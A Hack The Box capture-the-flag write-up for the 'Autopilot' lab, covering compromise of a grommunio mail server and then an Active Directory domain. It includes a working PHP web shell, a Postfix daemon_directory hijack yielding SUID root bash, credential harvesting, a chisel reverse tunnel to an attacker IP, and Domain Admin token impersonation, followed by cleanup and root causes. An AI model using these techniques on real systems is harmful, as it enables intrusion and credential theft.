**Lab:** Hack The Box — Autopilot  
**Date:** 23 October 2026  
**Target:** `10.129.3.216` / `grommunio.autopilot.htb`  
**Scope:** Authorized HTB lab environment.

---

## Flags

| Flag | Value |
|---|---|
| **User** | `HTB{user_flag_redacted}` |
| **Root** | `HTB{root_flag_redacted}` |

---

## Executive summary

Autopilot exposed a grommunio mail/files server. The starting credentials for
`deborah.hernandez` gave access to the webmail and Files application. The Files
data directory was both user-writable and PHP-executable, which produced command
execution as the `grofiles` service account. From there I recovered the
grommunio database credentials, added a temporary admin role, and abused the
grommunio admin API's `dbconf` commit hook to redirect Postfix's
`daemon_directory` to a user-controlled script. Postfix reloaded as root and
executed the script, giving a SUID root bash and the user flag.

With root on grommunio I recovered service-account passwords, decrypted S/MIME
mail and grommunio web sessions, and obtained credentials for the AD environment.
A reverse SOCKS tunnel through grommunio provided access to DC01 and WS02.
`stephanie.lewis` was a local administrator on WS02; `atexec.py` gave SYSTEM.
A Domain Admin token (`da-stephanie.lewis`) was present in an interactive
PowerShell process on WS02. I duplicated that token in-process, impersonated it,
and read the Administrator desktop on DC01 for the root flag.

The final step was cleanup: restoring Postfix, removing the temporary admin role
and web artifacts, clearing a DNS `ServerLevelPluginDll` value that had been set
during an attempted side path, and shutting down the tunnels.

---

## 1. Environment

| Host | Address | Role |
|---|---|---|
| External target | `10.129.3.216` | grommunio web/mail front end |
| grommunio | `172.16.20.10` | Internal mail/files server |
| DC01 | `172.16.20.1` | Domain controller |
| WS02 | `172.16.20.15` | Workstation / jump host |
| Attacker | `10.10.14.1` | HTB VPN address |

Domain: `autopilot.htb`  
Base DN: `DC=autopilot,DC=htb`

### Starting credentials

| Account | Password | Notes |
|---|---|---|
| `deborah.hernandez` | `[REDACTED]` | Initial webmail/Files access |

---

## 2. Initial access — grommunio webmail

### 2.1 Web login

I logged in to the grommunio web interface with the starting credentials:

```text
https://grommunio.autopilot.htb/web/
```

The successful login returned a `303` redirect to `/web/` and set the
grommunio session cookies:

```http
HTTP/2 303
set-cookie: __Secure-encryption-store-key=[COOKIE_REDACTED]; path=/; secure; HttpOnly; SameSite=None
set-cookie: webapp_title=deborah.hernandez; path=/; secure; HttpOnly; SameSite=Lax
set-cookie: __Secure-GROMMUNIO_WEB=[COOKIE_REDACTED]; path=/; secure; HttpOnly; SameSite=None
location: /web/
```

The `__Secure-encryption-store-key` cookie later became useful: grommunio uses
it to encrypt saved values in the server-side PHP session store.

### 2.2 Mailbox enumeration over EWS

The mailbox was reachable through the Exchange Web Services endpoint:

```text
https://grommunio.autopilot.htb/EWS/Exchange.asmx
```

Using Deborah's credentials with Basic auth, I enumerated folders and mail
items with `FindItem`/`GetItem` requests. The mailbox contained an S/MIME
encrypted message from Stephanie Lewis to Joshua Harris with the subject
**"Re: Congratulations on the promotion!"**. That message later yielded the
`sa-joshua.harris` credentials.

The EWS requests were scripted with Python; the relevant helper was
`ews_dump.py`, which walked the mailbox and saved the message metadata.

### 2.3 PHP execution in the Files data directory

The Files application stores user data under:

```text
/var/lib/grommunio-files/data/<user>/
```

That directory is writable through the Files WebDAV endpoint and is also served
under the web root as:

```text
https://grommunio.autopilot.htb/files/data/<user>/...
```

Because PHP files in that path are executed by the web server, a file upload is
also code execution. I first uploaded a harmless proof-of-execution file:

```php
<?php echo "PWNED_".php_uname(); ?>
```

and confirmed it executed. I then uploaded the actual command shell:

```php
<?php if(isset($_REQUEST["c"])){echo shell_exec($_REQUEST["c"]);} ?>
```

WebDAV upload:

```bash
curl -k \
  --resolve grommunio.autopilot.htb:443:10.129.3.216 \
  -u 'deborah.hernandez:[REDACTED]' \
  -T cmd.php \
  'https://grommunio.autopilot.htb/files/remote.php/dav/files/deborah.hernandez/cmd.php'
```

Execution URL:

```text
https://grommunio.autopilot.htb/files/data/deborah.hernandez/files/cmd.php
```

### 2.4 Command execution as `grofiles`

A small helper (`rce.sh`) sent commands to the shell:

```bash
#!/bin/bash
# usage: ./rce.sh 'command'
curl -k -s --max-time 90 \
  --resolve grommunio.autopilot.htb:443:10.129.3.216 \
  --data-urlencode "c=$*" \
  "https://grommunio.autopilot.htb/files/data/deborah.hernandez/files/cmd.php"
```

Example:

```bash
./rce.sh 'id; hostname; uname -a'
```

Output:

```text
uid=462(grofiles) gid=462(grofiles) groups=462(grofiles)
grommunio
Linux ...
```

This was arbitrary command execution as the unprivileged `grofiles` account.

---

## 3. Privilege escalation — Postfix `daemon_directory` hijack

### 3.1 Database access and temporary admin role

The grommunio database was reachable locally with the application credentials:

```bash
mysql -h127.0.0.1 -ugrommunio -p'[REDACTED]' grommunio
```

Deborah's user id was `7`. To use the administrative API, I added a temporary
role with the `SystemAdmin` permission and linked it to her account. The
effective statements against the grommunio schema were:

```sql
INSERT INTO admin_roles (id, name, description)
VALUES (1, 'ctfadmin', 'CTF temporary admin');

INSERT INTO admin_role_permission_relation (role_id, permission)
VALUES (1, 'SystemAdmin');

INSERT INTO admin_user_role_relation (user_id, role_id)
VALUES (7, 1);
```

> The role and relations were removed during cleanup.

### 3.2 Admin API login

The grommunio admin API listens only on loopback:

```text
https://127.0.0.1:8443/api/v1
```

Login with Deborah's credentials:

```bash
API=https://127.0.0.1:8443/api/v1
curl -sk -o /tmp/alogin.json "$API/login" \
  --data-urlencode 'user=deborah.hernandez@autopilot.htb' \
  --data-urlencode 'pass=[REDACTED]'
```

The response contained a JWT and CSRF token:

```json
{
  "grommunioAuthJwt": "...",
  "csrf": "..."
}
```

These were sent as:

```text
Cookie: grommunioAuthJwt=<jwt>
X-Csrf-Token: <csrf>
```

### 3.3 The `dbconf` commit hook

grommunio's `system/dbconf` API manages service configuration files. For
Postfix, the `grommunio-dbconf` service had a `commit_file` hook equivalent to:

```text
sudo postconf -e $FILE_S && systemctl reload postfix
```

That hook runs with elevated privileges. A `PUT` to the Postfix `main` config
therefore both writes `main.cf` and reloads Postfix.

The key configuration item is `daemon_directory`. On reload, Postfix executes
the `postfix-script` wrapper from that directory **as root**. If
`daemon_directory` points at a directory writable by `grofiles`, the wrapper is
attacker-controlled.

### 3.4 Delivering the payload

I created a `pwn` directory in Deborah's Files area and uploaded a malicious
`postfix-script` through WebDAV:

```bash
D=/var/lib/grommunio-files/data/deborah.hernandez/files/pwn
```

Payload (simplified):

```sh
#!/bin/sh
# Runs as root when Postfix reloads.
cp /root/user.txt /tmp/user.txt 2>/dev/null
chmod 644 /tmp/user.txt 2>/dev/null

for d in /tmp /var/tmp /dev/shm; do
  cp /usr/bin/bash "$d/rootbash" 2>/dev/null
  chmod 4755 "$d/rootbash" 2>/dev/null
done
exit 0
```

The script was made executable through the `grofiles` shell:

```bash
./rce.sh 'chmod 755 /var/lib/grommunio-files/data/deborah.hernandez/files/pwn/postfix-script'
```

Then I pointed `daemon_directory` at the `pwn` directory through the admin API:

```bash
curl -sk -X PUT "$API/system/dbconf/postfix/main/" \
  -H "Cookie: grommunioAuthJwt=$JWT" \
  -H "X-Csrf-Token: $CSRF" \
  -H 'Content-Type: application/json' \
  -d '{"data":{"daemon_directory":"/var/lib/grommunio-files/data/deborah.hernandez/files/pwn"}}'
```

The API applied the change and ran:

```text
postconf -e daemon_directory=/var/lib/grommunio-files/data/deborah.hernandez/files/pwn
systemctl reload postfix
```

Postfix reloaded and executed the uploaded `postfix-script` as root.

### 3.5 SUID root bash and the user flag

The payload created a SUID copy of bash. The first copy was in `/tmp`; a later
re-stage placed one in the web-accessible `pwn` directory so it could be used
through the webshell:

```text
/var/lib/grommunio-files/data/deborah.hernandez/files/pwn/rootbash
```

Check:

```bash
./rce.sh '/var/lib/grommunio-files/data/deborah.hernandez/files/pwn/rootbash -p -c "id"'
```

Output:

```text
uid=462(grofiles) gid=462(grofiles) euid=0(root) groups=462(grofiles)
```

The payload had copied `/root/user.txt` to `/tmp/user.txt`. Reading it gave the
user flag:

```bash
./rce.sh 'cat /tmp/user.txt'
```

```text
HTB{user_flag_redacted}
```

At this point grommunio was fully compromised as root.

---

## 4. Credential harvesting from grommunio

### 4.1 Database and service accounts

With root on grommunio I read the application configuration and database. The
following secrets were recovered:

| Secret | Value |
|---|---|
| MySQL `grommunio` user | `[REDACTED]` |
| `svc_ldap` | `[REDACTED]` |
| `svc_smime` | `[REDACTED]` |
| S/MIME passphrase | `[REDACTED]` |

`svc_ldap` had LDAP read access to the domain. `svc_smime` was the S/MIME
service account used by the mail stack.

### 4.2 S/MIME mail

The mailbox data lives under:

```text
/var/lib/gromox/user/autopilot.htb/<user>/eml/
```

I enumerated the messages with `find` and a small Python parser:

```bash
find /var/lib/gromox/user/autopilot.htb -path '*/eml/*' -type f -print
```

The interesting message was an S/MIME encrypted mail from
`stephanie.lewis@autopilot.htb` to `joshua.harris@autopilot.htb`:

```text
Subject: Re: Congratulations on the promotion!
```

The grommunio S/MIME plugin stores per-user PKCS#12 material. I located the
relevant blobs with `findp12.py`/`getp12.py`; some were Zstandard-compressed
(the blobs begin with the magic bytes `28 b5 2f fd`). After extracting the
recipient certificate and private key, I decrypted the message using the S/MIME
passphrase.

The decrypted body contained:

```text
User: sa-joshua.harris

Pass: [REDACTED]
```

This account was the service administrator for Joshua Harris.

### 4.3 grommunio web session store

grommunio stores web sessions under:

```text
/var/lib/grommunio-web/session/sess_*
```

The session payload is PHP-serialized data with an `encryption-store` section.
Each value is encrypted, and the session record includes:

- the encrypted `username`
- the encrypted `password`
- the encrypted `smime` passphrase
- the encryption IV
- a frontend fingerprint

The `__Secure-encryption-store-key` cookie set at login is the key material for
the store. The session class (`class.encryptionstore.php`) shows how the values
are encrypted and decrypted.

Using the session files and the encryption-store key, I recovered the saved
credentials:

| Account | Password |
|---|---|
| `stephanie.lewis` | `[REDACTED]` |
| `joshua.harris` | `[REDACTED]` |
| `deborah.hernandez` | `[REDACTED]` |
| S/MIME passphrase | `[REDACTED]` |

### 4.4 Recovered credential set

| Account | Secret | Access |
|---|---|---|
| `deborah.hernandez` | `[REDACTED]` | Webmail/Files |
| `svc_ldap` | `[REDACTED]` | LDAP/LDAPS |
| `svc_smime` | `[REDACTED]` | S/MIME service |
| `stephanie.lewis` | `[REDACTED]` | WS02 local administrator |
| `joshua.harris` | `[REDACTED]` | User mailbox |
| `sa-joshua.harris` | `[REDACTED]` | System Administrators, DnsAdmins |
| MySQL `grommunio` | `[REDACTED]` | grommunio DB |
| S/MIME passphrase | `[REDACTED]` | S/MIME key store |

---

## 5. AD enumeration and pivot

### 5.1 LDAP enumeration with `svc_ldap`

The domain controller was reachable over LDAPS:

```bash
ldapsearch -x -H ldaps://172.16.20.1:636 \
  -D 'svc_ldap@autopilot.htb' \
  -w '[REDACTED]' \
  -b 'DC=autopilot,DC=htb'
```

I also used Python `ldap3` scripts for targeted queries. The enumeration
confirmed:

- `sa-joshua.harris` was a member of **System Administrators** and
  **DnsAdmins**.
- `sa-joshua.harris` was **not** a local administrator on DC01 or WS02.
- `stephanie.lewis` was a local administrator on **WS02**.
- `da-stephanie.lewis` was a Domain Admin account.
- WS02 was at `172.16.20.15`; DC01 was at `172.16.20.1`.

### 5.2 ADCS enumeration

AD Certificate Services was present. I ran `certipy` with the `svc_ldap`
credentials:

```bash
certipy find \
  -u 'svc_ldap@autopilot.htb' \
  -p '[REDACTED]' \
  -dc-ip 172.16.20.1 \
  -vulnerable
```

The CA `autopilot-DC01-CA` and the published templates were identified. The
final path did not require a certificate attack, so this was left as an
alternate route.

### 5.3 Reverse SOCKS tunnel with chisel

Direct access to `172.16.20.0/24` was not available from the attack host. I
uploaded `chisel` to grommunio through the HTTP staging server and started a
reverse SOCKS tunnel.

On the attack host:

```bash
./chisel server --port 9002 --reverse --verbose
```

On grommunio, from the root shell:

```bash
./chisel client --keepalive 15s 10.10.14.1:9002 R:socks
```

The SOCKS5 proxy was then available locally at:

```text
127.0.0.1:1080
```

The chisel client was run as root so it could reach the internal network and
remain stable for the AD tooling.

### 5.4 `socksconnect.so` — transparent SOCKS for Impacket

Many AD tools do not natively support SOCKS5. I compiled a small `LD_PRELOAD`
shim that intercepts `connect()` and redirects connections for internal
addresses (`172.16.0.0/16` and `10.129.3.216`) through the SOCKS proxy.

Compile:

```bash
gcc -shared -fPIC -o socksconnect.so socksconnect.c -ldl
```

Use:

```bash
export LD_PRELOAD=/tmp/work/socksconnect.so
```

For HTTP services on grommunio's loopback (including the admin API), `curl`
was pointed at the SOCKS proxy directly:

```bash
curl --socks5-hostname 127.0.0.1:1080 -k https://127.0.0.1:8443/api/v1/...
```

---

## 6. WS02 — SYSTEM and Domain Admin token

### 6.1 SYSTEM via `atexec`

`stephanie.lewis` was a local administrator on WS02. Impacket's `atexec.py`
creates a scheduled task and runs the command as `SYSTEM`:

```bash
LD_PRELOAD=/tmp/work/socksconnect.so \
  atexec.py 'autopilot.htb/stephanie.lewis:[REDACTED]@172.16.20.15' \
  'cmd.exe /c whoami'
```

Result:

```text
nt authority\system
```

### 6.2 Finding the Domain Admin token

WS02 had an interactive session (session 1) with a PowerShell process running
as the Domain Admin account `da-stephanie.lewis`. Process and session
enumeration identified:

```text
PID 5472 — powershell.exe — session 1 — AUTOPILOT\da-stephanie.lewis
```

A first attempt used `CreateProcessWithTokenW` to spawn a child process under
the duplicated token. The children exited immediately, so I switched to
in-process impersonation.

### 6.3 In-process token impersonation

`DaAction2.cs` performs the following:

1. `OpenProcess` on PID 5472.
2. `OpenProcessToken` with `TOKEN_DUPLICATE | TOKEN_QUERY | TOKEN_IMPERSONATE`.
3. `DuplicateTokenEx` with `SecurityImpersonation`.
4. `WindowsIdentity.Impersonate(...)`.
5. Read the target file over SMB using the impersonated identity.

The program was compiled on WS02 with `csc.exe` and executed:

```powershell
C:\Windows\Temp\DaAction2.exe 5472 smbread
```

Output:

```text
=== start 2026-10-23 06:26:23Z args=5472 smbread
Impersonated: AUTOPILOT\da-stephanie.lewis IsSystem=False ImpLevel=Impersonation AuthType=Negotiate
IsInRole(DA)=False IsInRole(EA)=False
try \\172.16.20.1\C$\Users\Administrator\Desktop\root.txt
  exists=True
  CONTENT: HTB{root_flag_redacted}
C$ entries=14 first=\\172.16.20.1\C$\$Recycle.Bin
=== done
```

The `IsInRole(DA)=False` result is a token/group-evaluation quirk; the SMB
access to `C$` and the successful read of the Administrator desktop prove the
token had the necessary rights.

### 6.4 Root flag

The root flag was read from:

```text
\\172.16.20.1\C$\Users\Administrator\Desktop\root.txt
```

```text
HTB{root_flag_redacted}
```

---

## 7. Cleanup

The engagement was cleaned up after the flags were captured.

### 7.1 Restoring Postfix

The final root payload restored the packaged Postfix path and reloaded the
service:

```bash
/usr/sbin/postconf -e 'daemon_directory=/usr/lib/postfix/bin'
/usr/sbin/postfix reload
```

`daemon_directory` was verified as `/usr/lib/postfix/bin`, `systemctl
is-active postfix` returned `active`, and the SMTP banner began with `220`.

The compiled default `/usr/libexec/postfix` and an earlier `/usr/lib/postfix/sbin`
attempt did not match this host's package layout; `/usr/lib/postfix/bin` was the
working directory.

### 7.2 Removing the temporary admin role

The temporary `ctfadmin` role and its relations were deleted directly from the
grommunio database:

```sql
DELETE FROM configs
WHERE service='postfix' AND file='main' AND `key`='daemon_directory';

DELETE FROM admin_role_permission_relation WHERE role_id=1;
DELETE FROM admin_user_role_relation WHERE role_id=1;
DELETE FROM admin_roles WHERE id=1;
```

### 7.3 Removing web artifacts

The cleanup removed:

- the `cmd.php` webshell and test PHP files
- the `pwn` directory and the uploaded `postfix-script`
- the SUID `rootbash` copies in `/tmp`, `/var/tmp`, `/dev/shm`, and the Files
  `pwn` directory
- the `files_versions` entries for the uploaded files
- temporary scripts and logs on grommunio

### 7.4 Clearing the DNS plugin value

During an attempted `DnsAdmins` side path, the DNS
`ServerLevelPluginDll` value had been set to a UNC path pointing at a listener
on grommunio. The listener only observed the connection; no DLL was loaded.
The value was cleared over Samba's DNS RPC interface using the
`sa-joshua.harris` credentials:

```bash
python3 dnsclear.py
```

The value was verified empty after the change.

### 7.5 Shutting down the tunnels

- The chisel client on grommunio was killed.
- The SMB listener on grommunio was killed.
- The local chisel server on port `9002` was stopped.
- The local HTTP staging server on port `8000` was stopped.
- No listeners remained on `1080`, `9002`, or `8000`.

The target was intentionally left in a clean state and access was closed.

---

## 8. Root causes and takeaways

1. **PHP execution in user-writable storage.** The Files data directory was
   writable via WebDAV and executable by the web server. A user-supplied `.php`
   file therefore became remote code execution as `grofiles`.

2. **Privileged Postfix configuration through the admin API.** The
   `grommunio-dbconf` commit hook runs `postconf` and `systemctl reload postfix`
   with elevated privileges. Because `daemon_directory` could be pointed at a
   writable directory, the reload executed an attacker-controlled
   `postfix-script` as root.

3. **Sensitive credentials in mail and session storage.** The S/MIME mailbox
   contained a service-admin password, and the grommunio web session store
   contained reusable user passwords. Both were recoverable after host
   compromise.

4. **Over-privileged local administrator.** `stephanie.lewis` was a local
   administrator on WS02, which allowed `atexec.py` to run as SYSTEM.

5. **Domain Admin token on a workstation.** An interactive PowerShell process
   on WS02 held a `da-stephanie.lewis` token. SYSTEM-level token duplication
   and in-process impersonation converted that into domain-wide SMB access.

6. **Service-account hygiene.** `sa-joshua.harris` was in System Administrators
   and DnsAdmins, and its password was sent by email. The account was not a
   local admin on the target hosts, but its DNS rights enabled a separate
   attack path.

---

## Appendix A — Key commands

```bash
# Web shell
curl -k --resolve grommunio.autopilot.htb:443:10.129.3.216 \
  --data-urlencode "c=id" \
  https://grommunio.autopilot.htb/files/data/deborah.hernandez/files/cmd.php

# Admin API login
curl -sk https://127.0.0.1:8443/api/v1/login \
  --data-urlencode 'user=deborah.hernandez@autopilot.htb' \
  --data-urlencode 'pass=[REDACTED]'

# Redirect Postfix daemon_directory
curl -sk -X PUT https://127.0.0.1:8443/api/v1/system/dbconf/postfix/main/ \
  -H "Cookie: grommunioAuthJwt=$JWT" \
  -H "X-Csrf-Token: $CSRF" \
  -H 'Content-Type: application/json' \
  -d '{"data":{"daemon_directory":"/var/lib/grommunio-files/data/deborah.hernandez/files/pwn"}}'

# SUID root shell
/var/lib/grommunio-files/data/deborah.hernandez/files/pwn/rootbash -p -c 'id'

# chisel server (attacker)
./chisel server --port 9002 --reverse --verbose

# chisel client (grommunio, root)
./chisel client --keepalive 15s 10.10.14.1:9002 R:socks

# Impacket through SOCKS
LD_PRELOAD=/tmp/work/socksconnect.so \
  atexec.py 'autopilot.htb/stephanie.lewis:[REDACTED]@172.16.20.15' \
  'cmd.exe /c whoami'

# DA token impersonation + SMB read
DaAction2.exe 5472 smbread

# Restore Postfix
/usr/sbin/postconf -e 'daemon_directory=/usr/lib/postfix/bin'
/usr/sbin/postfix reload
```

---

## Appendix B — Recovered credentials

```text
deborah.hernandez : [REDACTED]
svc_ldap          : [REDACTED]
svc_smime         : [REDACTED]
stephanie.lewis   : [REDACTED]
joshua.harris     : [REDACTED]
sa-joshua.harris  : [REDACTED]
mysql grommunio   : [REDACTED]
S/MIME passphrase : [REDACTED]
```

---

## Appendix C — Artifacts used

| Artifact | Purpose |
|---|---|
| `cmd.php` | PHP command shell in Deborah's Files directory |
| `rce.sh` / `runroot.sh` | Helpers to run commands and the SUID bash |
| `stage_payload.sh` / `stage_payload2.sh` | Postfix hijack payload (SUID bash, flag copy) |
| `trigger_privesc.sh` | Admin API `dbconf` trigger |
| `sessions_b64.txt` | Base64 grommunio web-session payloads |
| `dec.txt` | Decrypted S/MIME mail with `sa-joshua.harris` credentials |
| `logins.json` / `key4.db` | Thunderbird saved-login data |
| `socksconnect.c` / `socksconnect.so` | SOCKS5 `LD_PRELOAD` shim |
| `chisel_server.log` | Reverse SOCKS tunnel log |
| `DaAction2.cs` | In-process DA token impersonation and SMB read |
| `TokenThief.cs` | Token/process enumeration |
| `dnsclear.py` | DNS `ServerLevelPluginDll` cleanup |
| `postfix-script` | Final root cleanup/restore script |

---

*Writeup generated from the engagement notes and artifacts in `/tmp/work`.*
